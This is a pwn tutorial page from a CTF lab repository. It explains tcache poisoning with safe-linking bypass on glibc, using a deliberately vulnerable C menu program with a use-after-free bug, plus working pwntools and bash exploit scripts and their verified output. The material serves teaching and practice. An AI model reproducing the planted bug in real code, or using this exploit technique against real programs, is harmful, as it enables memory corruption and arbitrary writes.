# Tcache poisoning (arbitrary allocation)

> **Category:** PWN · Heap · **Difficulty:** Intermediate → Advanced · **Owner:** P3 · **Lab demo:** `solves/s11_tcache_poisoning.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Heap double free (tcache dup)](../heap-double-free/README.md) · [Heap use-after-free (UAF)](../heap-use-after-free/README.md) · [GOT overwrite](../got-overwrite/README.md)
> **Practice first:** exercise P11 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** Overwrite the `next` pointer of a freed tcache chunk; after two allocations malloc returns your chosen address, giving an arbitrary write.
- **Objective:** Redirect malloc onto a target (global variable, GOT, `__free_hook` on old glibc, a stack address).
- **Concepts:** Tcache singly linked list, safe-linking, alignment checks.
- **Typical difficulty:** Intermediate → Advanced.

## Recognition

- UAF write on freed chunks (edit after free).
- A target you want to write: a global flag/variable, GOT (partial RELRO), a function pointer.

## Prerequisites

- glibc heap basics: `malloc(n)` returns a chunk of size `(n + 8)` rounded up to 16 (min 0x20) with an 8-byte size field before the user data. Freed small chunks go to the per-thread **tcache** (7 per size) as a singly linked list.
- Safe-linking (glibc ≥ 2.32): a freed chunk stores `next` as `(address_of_next_field >> 12) ^ next`. A freed chunk whose list ends gives you `address >> 12` directly: the heap key.
- Targets must be 16-byte aligned (malloc checks `aligned_OK`).
- Lab binaries use the machine's own glibc (verified on 2.39; Kali currently ships 2.4x with the same tcache rules).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| pwndbg `heap` / `bins` / `vis_heap_chunks` | See chunks, tcache and fastbins live | `gdb ./chall` → break after free → `bins` |
| pwntools `u64` | Turn the leaked bytes into an integer | `key = u64(io.recv(8))` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- `nm ./chall | grep target` for the target address when there is no PIE

## Solving workflow

1. Allocate two chunks of the same size, free both (bin: B → A).
2. Read freed A: its next is `A >> 12` (key).
3. Write freed B's next = `key ^ target`.
4. Allocate twice: the second returns `target`; write your value.

**If that fails:**
- No UAF read → partial-overwrite the mangled pointer only if you know enough bits; or leak via another bug.
- glibc < 2.32: no mangling, write the target directly.

## Worked example (verified in the local lab)

Menu program with 0x38-byte notes (alloc, free, edit after free, show 8 raw bytes) and a global `target` that must become 0xdeadbeef.

Challenge files (`public/11/`): `11_tcache_poisoning.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/11_tcache_poisoning.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/11_tcache_poisoning.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Tcache poisoning: use-after-free read + write on 0x40-byte notes. Corrupt a freed chunk's next pointer
   so malloc returns a chunk on top of the global 'target'. glibc >= 2.32 mangles next pointers
   (safe-linking: stored = (address_of_field >> 12) ^ pointer), so leak the heap first. */
long target __attribute__((aligned(16))) = 0;
static char *notes[4];
int main(void) {
    setup();
    for (;;) {
        int c = 0, i = 0;
        printf("1) alloc  2) free  3) edit  4) show  5) unlock  6) quit\n> ");
        if (scanf("%d%*c", &c) != 1) return 0;
        if (c >= 1 && c <= 4) { printf("index: "); if (scanf("%d%*c", &i) != 1 || i < 0 || i > 3) continue; }
        if (c == 1) { notes[i] = malloc(0x38); puts("ok"); }
        else if (c == 2 && notes[i]) { free(notes[i]); puts("freed"); }           /* BUG: pointer kept */
        else if (c == 3 && notes[i]) { printf("data: "); read(0, notes[i], 0x38); }
        else if (c == 4 && notes[i]) { write(1, notes[i], 8); puts(""); }          /* raw 8 bytes */
        else if (c == 5) { if (target == 0xdeadbeef) print_flag(); else printf("target = %#lx\n", target); }
        else if (c == 6) return 0;
    }
}
```
<!-- END lab-source src/11_tcache_poisoning.c -->

<!-- BEGIN demo-code s11 -->
_File: `challenges/pwn/scripts/lab/solves/s11_tcache_poisoning.py`_

```python
"""11 Tcache poisoning with safe-linking: leak the heap key from a freed chunk, point a freed chunk's
next pointer at the global 'target', allocate twice and write 0xdeadbeef there."""
from common import start, step, show, done, find_flag, protections
from pwn import p64, u64

elf, io = start("11")
show("protections", protections(elf))
target = elf.symbols["target"]
show("&target (no PIE: fixed)", hex(target))
def menu(c, i=None):
    io.sendlineafter(b"> ", str(c).encode())
    if i is not None:
        io.sendlineafter(b"index: ", str(i).encode())
menu(1, 0); io.recvline(); menu(1, 1); io.recvline()
menu(2, 0); io.recvline(); menu(2, 1); io.recvline()
step("Tcache bin now: note1 -> note0 -> NULL. note0's next = (addr >> 12) ^ NULL = the heap key")
menu(4, 0)
key = u64(io.recv(8)); io.recvline()
show("leaked key (heap address >> 12)", hex(key))
step("Overwrite note1's next with mangle(target) = key ^ target (both chunks sit in the same heap page)")
menu(3, 1); io.sendafter(b"data: ", p64(key ^ target))
menu(1, 2); io.recvline()                      # returns note1
menu(1, 3); io.recvline()                      # returns &target
menu(3, 3); io.sendafter(b"data: ", p64(0xdeadbeef))
menu(5)
out = io.recvuntil(b"> ")
show("unlock", out)
done(find_flag(out))
```
<!-- END demo-code s11 -->

Output of the verified run:

<!-- BEGIN demo-output s11 -->
```text
$ python3 solves/s11_tcache_poisoning.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    &target (no PIE: fixed): 0x4040a0
[*] Tcache bin now: note1 -> note0 -> NULL. note0's next = (addr >> 12) ^ NULL = the heap key
    leaked key (heap address >> 12): 0x33c9c
[*] Overwrite note1's next with mangle(target) = key ^ target (both chunks sit in the same heap page)
    unlock: b'FLAG{poisoned_tcache_points_anywhere}\n\n1) alloc  2) free  3) edit  4) show  5) unlock  6) quit\n> '
[+] FLAG: FLAG{poisoned_tcache_points_anywhere}
```
<!-- END demo-output s11 -->

**Why it works:** malloc follows the poisoned list: B first, then `REVEAL(next)` = target. Both chunks are in the same 4 KB heap page, so A's key also unmangles B's pointer.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s11 -->
_File: `challenges/pwn/scripts/lab/solves/s11_tcache_poisoning.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 11 Tcache poisoning from a Kali terminal: a bash coprocess keeps the program open, 'show' leaks 8 raw bytes
# (the safe-linking key), bash arithmetic mangles &target, and the fifth menu entry checks the result.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=11; cd ../public/$N
p64() { perl -e 'print pack("Q<", hex($ARGV[0]))' "$1"; }       # 8-byte little-endian
target=$(nm chall | awk '$3=="target"{print $1}'); echo "[*] &target = 0x$target"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"
upto() { local s=""; while IFS= read -r -d '' -n1 c <&$IN; do s+=$c; [[ $s == *"$1" ]] && break; done; }
cmd() { upto '> '; echo "$1" >&$OUT; [ $# -gt 1 ] && { upto 'index: '; echo "$2" >&$OUT; }; return 0; }
cmd 1 0; cmd 1 1; cmd 2 0; cmd 2 1
cmd 4 0; key=$(head -c 8 <&$IN | xxd -p | fold -w2 | tac | tr -d '\n'); echo "[*] leaked key 0x$key"
cmd 3 1; upto 'data: '; p64 "$(printf '%x' $(( 0x$key ^ 0x$target )))" >&$OUT
cmd 1 2; cmd 1 3; cmd 3 3; upto 'data: '; p64 deadbeef >&$OUT
cmd 5; read -t 5 -r line <&$IN; echo "$line" | tee /tmp/o$N
cmd 6
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s11 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s11 -->
```text
$ bash solves/s11_tcache_poisoning.sh
[*] &target = 0x00000000004040a0
[*] leaked key 0x000000000002b522
FLAG{poisoned_tcache_points_anywhere}
[+] FLAG: FLAG{poisoned_tcache_points_anywhere}
```
<!-- END demo-kali-output s11 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Forgetting safe-linking (pointer looks right, malloc crashes with `unaligned tcache chunk detected`).
- Target not 16-byte aligned.
- Only one chunk in the bin: the count must allow two allocations.

### Advanced techniques and variations

- Targets on modern glibc: GOT (partial RELRO), `_IO_list_all`/FSOP, stack return addresses via `environ` leak.
- `__malloc_hook`/`__free_hook` were removed in glibc 2.34.

## Quick reference

| Clue / situation | First action |
|---|---|
| UAF read + write, same size | Leak key, poison next, allocate twice |
| `unaligned tcache chunk` | Forgot mangling or misaligned target |
